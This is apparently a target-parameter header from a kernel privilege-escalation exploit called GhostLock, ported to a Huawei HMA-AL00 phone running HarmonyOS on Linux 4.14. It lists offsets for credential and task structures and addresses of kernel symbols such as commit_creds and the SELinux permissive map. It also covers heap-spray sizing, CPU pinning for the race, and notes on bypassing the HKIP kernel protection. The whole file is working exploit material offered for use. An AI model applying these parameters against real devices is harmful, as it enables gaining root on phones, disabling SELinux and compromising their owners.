/* HMA-AL00 / Kirin 980 / HarmonyOS 4.0.0 / Linux 4.14.116
 *
 * Target parameters for the GhostLock (CVE-2026-43499) port.
 *
 * PROVENANCE
 *   Everything marked [D] was read out of the device:
 *     - config:  /proc/config.gz is world-readable on this build (7069 lines,
 *                captured in recon/kernel_config.txt)
 *     - offsets: derived from that config by compiling the Huawei GPL source
 *                tree with the same options.  scripts/verify-offsets.py
 *                re-checks all of them (110/110) after every rebuild.
 *   Everything marked [R] must be measured on the device at run time and is
 *   therefore NOT a constant here -- see the runtime calibration in stack.c.
 *
 * The one thing that cannot be derived offline is stack-frame geometry,
 * because it is decided by the compiler.  This device is clang 9 + LTO; the
 * offline reference build is gcc 8.4 + no LTO, and the two differ by 0x100
 * bytes on rt_waiter's depth (notes/REPORT.md §6.2).  Hardcoding either
 * number is wrong, so the exploit measures it (geom.c) before it ever writes.
 */
#ifndef TARGET_HMA_AL00_H
#define TARGET_HMA_AL00_H

/* ------------------------------------------------------------------ */
/* Address space  [D] CONFIG_ARM64_VA_BITS=39, PHYS_OFFSET=0x80000000   */
/* ------------------------------------------------------------------ */
#define KIMAGE_TEXT_BASE      0xffffff8008080000ULL  /* [D] ELF entry point */
#define KIMAGE_WINDOW         (1ULL << 37)           /* [D] KASLR range 128G */
#define KASLR_ALIGN           0x200000ULL            /* [D] 2 MiB text alignment */

/* ------------------------------------------------------------------ */
/* struct rt_mutex_waiter  size 96  [D]  Huawei adds 16 bytes:          */
/*   CONFIG_HW_FUTEX_PI / HW_QOS_THREAD / HUAWEI_SCHED_VIP all =y       */
/*   -> prio is 0x50, NOT the upstream/HLK 0x40.                        */
/* ------------------------------------------------------------------ */
#define WAITER_SIZE              0x60
#define WAITER_TREE_ENTRY_OFF    0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF          0x30
#define WAITER_LOCK_OFF          0x38
#define WAITER_MAJOR_PRIO_OFF    0x40
#define WAITER_MAJOR_ONLY_OFF    0x44
#define WAITER_QOS_OFF           0x48
#define WAITER_VIP_PRIO_OFF      0x4c
#define WAITER_PRIO_OFF          0x50   /* <-- stamping target on this device */
#define WAITER_DEADLINE_OFF      0x58

/* ------------------------------------------------------------------ */
/* struct rt_mutex  size 32  [D]                                        */
/* ------------------------------------------------------------------ */
#define RT_MUTEX_WAIT_LOCK_OFF   0x00
#define RT_MUTEX_WAITERS_OFF     0x08
#define RT_MUTEX_OWNER_OFF       0x18

/* ------------------------------------------------------------------ */
/* struct cred  size 168, cred_jar object 192  [D]                      */
/*   CONFIG_HKIP_PROTECT_CRED is not set -> cred is writable            */
/* ------------------------------------------------------------------ */
#define CRED_UID_OFF             0x04
#define CRED_GID_OFF             0x08
#define CRED_SUID_OFF            0x0c
#define CRED_SGID_OFF            0x10
#define CRED_EUID_OFF            0x14
#define CRED_EGID_OFF            0x18
#define CRED_FSUID_OFF           0x1c
#define CRED_FSGID_OFF           0x20
#define CRED_SECUREBITS_OFF      0x24
#define CRED_CAP_INHERITABLE_OFF 0x28
#define CRED_CAP_PERMITTED_OFF   0x30
#define CRED_CAP_EFFECTIVE_OFF   0x38   /* <-- not 0x28 */
#define CRED_CAP_BSET_OFF        0x40
#define CRED_CAP_AMBIENT_OFF     0x48
#define CRED_SECURITY_OFF        0x78
#define CRED_USER_OFF            0x80
#define CRED_USER_NS_OFF         0x88
#define CRED_GROUP_INFO_OFF      0x90
#define CRED_JAR_OBJS             21     /* order-0, 192B objects */

/* ------------------------------------------------------------------ */
/* struct task_struct  size 4032  [D]                                   */
/* ------------------------------------------------------------------ */
#define TASK_STACK_OFF           0x020
#define TASK_PRIO_OFF            0x140
#define TASK_STATIC_PRIO_OFF     0x144
#define TASK_NORMAL_PRIO_OFF     0x148
#define TASK_SCHED_CLASS_OFF     0x150
#define TASK_TASKS_OFF           0x5f0
#define TASK_PID_OFF             0x6f0   /* <-- HKIP bypass: write 0 */
#define TASK_TGID_OFF            0x6f4
#define TASK_REAL_CRED_OFF       0x8a0
#define TASK_CRED_OFF            0x8a8
#define TASK_COMM_OFF            0x8b0
#define TASK_SIGNAL_OFF          0x8e0
#define TASK_PI_LOCK_OFF         0x974
#define TASK_PI_WAITERS_OFF      0x980
#define TASK_PI_TOP_TASK_OFF     0x990
#define TASK_PI_BLOCKED_ON_OFF   0x998

/* ------------------------------------------------------------------ */
/* struct file_operations  size 240  [D]                                */
/* ------------------------------------------------------------------ */
#define FOPS_READ_OFF            0x10
#define FOPS_WRITE_OFF           0x18
#define FOPS_READ_ITER_OFF       0x20
#define FOPS_WRITE_ITER_OFF      0x28
#define FOPS_IOCTL_OFF           0x48
#define FOPS_COMPAT_IOCTL_OFF    0x50
#define FOPS_MMAP_OFF            0x58
#define FOPS_OPEN_OFF            0x60   /* <-- 0x70 in the OP7P port */
#define FOPS_RELEASE_OFF         0x70   /* <-- 0x80 in the OP7P port */
#define FOPS_SPLICE_READ_OFF     0xb8   /* <-- 0x98 in the 4.14-arm64 port */
#define FOPS_SHOW_FDINFO_OFF     0xd0

/* ------------------------------------------------------------------ */
/* Symbols: offsets from KIMAGE_TEXT_BASE  [D] build/System.map         */
/* Add the runtime slide.                                               */
/* ------------------------------------------------------------------ */
#define SYM_INIT_TASK          0x23732c0ULL
#define SYM_INIT_CRED          0x23830c0ULL
#define SYM_INIT_USER_NS       0x2381a00ULL
#define SYM_INIT_GROUPS        0x2383168ULL

#define SYM_COMMIT_CREDS       0x4f120ULL
#define SYM_PREPARE_KERNEL_CRED 0x4f6f0ULL
#define SYM_REMOVE_WAITER      0x9ebc0ULL
#define SYM_ADJUST_PRIO_CHAIN  0x9e3b0ULL

#define SYM_RT_SCHED_CLASS     0x154dca0ULL  /* slide leak by read-back */
#define SYM_FAIR_SCHED_CLASS   0x154dba8ULL

#define SYM_ASHMEM_FOPS        0x167ded8ULL
#define SYM_ASHMEM_MISC        0x2663bd0ULL
#define SYM_NOOP_LLSEEK        0x1e35b0ULL
#define SYM_CONFIGFS_READ_FILE 0x27a0f0ULL
#define SYM_CONFIGFS_WRITE_BIN 0x27a4a0ULL
#define SYM_CONFIGFS_WRITE     0x27a7c0ULL
#define SYM_GENERIC_SPLICE_READ 0x21eee0ULL

#define SYM_KMALLOC_CACHES     0x15401f0ULL
#define SYM_SECURITY_HOOK_HEADS 0x15406a8ULL
#define SYM_ANON_PIPE_BUF_OPS  0x1566668ULL
#define SYM_POLICYDB           0x28cd5c8ULL
#define SYM_SELINUX_ENABLED    0x15413a8ULL
#define SYM_EMPTY_ZERO_PAGE    0x2784000ULL
#define SYM_ROOT_TASK_GROUP    0x2788ac0ULL
#define SYM_SYSCTL_BOOTID      0x290c100ULL
#define SYM_LOGGERS            0x23673d8ULL

#define SYM_HKIP_UID_ROOT_BITS 0x298c000ULL

/* policydb.permissive_map (struct ebitmap: node @+0, highbit @+8) */
#define POLICYDB_PERMISSIVE_NODE 0x1c0
#define POLICYDB_PERMISSIVE_HIGHBIT 0x1c8

/* ------------------------------------------------------------------ */
/* Slab / heap  [D] CONFIG_SLUB + FREELIST_RANDOM + FREELIST_HARDENED   */
/* ------------------------------------------------------------------ */
#define SLAB_BYTES             0x8000ULL  /* order-3 = 32 KiB */
#define MM_STRUCT_CACHE_STRIDE 0x380      /* /proc/slabinfo objsize on HMA-AL00 and QEMU */
#define MM_OBJS_PER_SLAB       36         /* /proc/slabinfo, 8-page mm_struct slabs */
#define KMALLOC4K_OBJS         8          /* 4096B order-3 */

/* AF_UNIX DGRAM: 3776 + 0x140 skb_shared_info == one dma-kmalloc-4k object */
#define SPRAY_LEN              3776
#define SKB_SHARED_INFO        0x140

#define PIPE_DEF_BUFFERS       16         /* [D] -> pipe->bufs = 640B */
#define PIPE_BUFFER_SIZE       0x28

/* ------------------------------------------------------------------ */
/* CPU topology  [D] measured on the device                             */
/*   cpu0-3 A55 cap=317 / cpu4-5 A76 cap=752 / cpu6-7 A76 cap=1024       */
/*   Cross-cache and timing-critical work must stay inside one A76 DSU  */
/*   partition: cpu6 + cpu7.                                            */
/* ------------------------------------------------------------------ */
#define CPU_STAMP      6
#define CPU_TRIGGER    7
#define CPU_SPRAY      0
#define CPU_MAIN       1
#define NR_CPUS_DEVICE 8

/* ------------------------------------------------------------------ */
/* Runtime-measured, NOT constants:                                    */
/*   WAITER_STACK_DEPTH   E-0x???   (compiler dependent, see geom.c)     */
/*   KASLR_SLIDE          actual slide (see slide.c)                    */
/* ------------------------------------------------------------------ */

#endif /* TARGET_HMA_AL00_H */
